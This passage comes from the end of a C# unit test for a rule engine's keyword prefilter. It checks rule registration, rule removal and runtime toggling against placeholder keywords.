        Assert.Equal(["pf-a"], engine.Evaluate(Probe("kw-alpha")).Select(m => m.RuleId));

        Assert.True(engine.RemoveRule("pf-c"));
        Assert.Empty(engine.Evaluate(Probe("kw-gamma")));
        engine.RegisterRule(KeywordRule("pf-a", "kw-delta"));
        Assert.Empty(engine.Evaluate(Probe("kw-alpha")));
        Assert.Equal(["pf-a"], engine.Evaluate(Probe("kw-delta")).Select(m => m.RuleId));
        AssertPrefilteredMatchesLinear(engine, "kw-alpha", "kw-gamma", "kw-delta", "none");

        // Runtime toggle republishes too, in both directions.
        engine.SetKeywordPrefilterEnabled(false);
        Assert.Equal(["pf-a"], engine.Evaluate(Probe("kw-delta")).Select(m => m.RuleId));
        engine.SetKeywordPrefilterEnabled(true);
        Assert.Equal(["pf-a"], engine.Evaluate(Probe("kw-delta")).Select(m => m.RuleId));
        Assert.Empty(engine.Evaluate(Probe("kw-alpha")));
    }
}
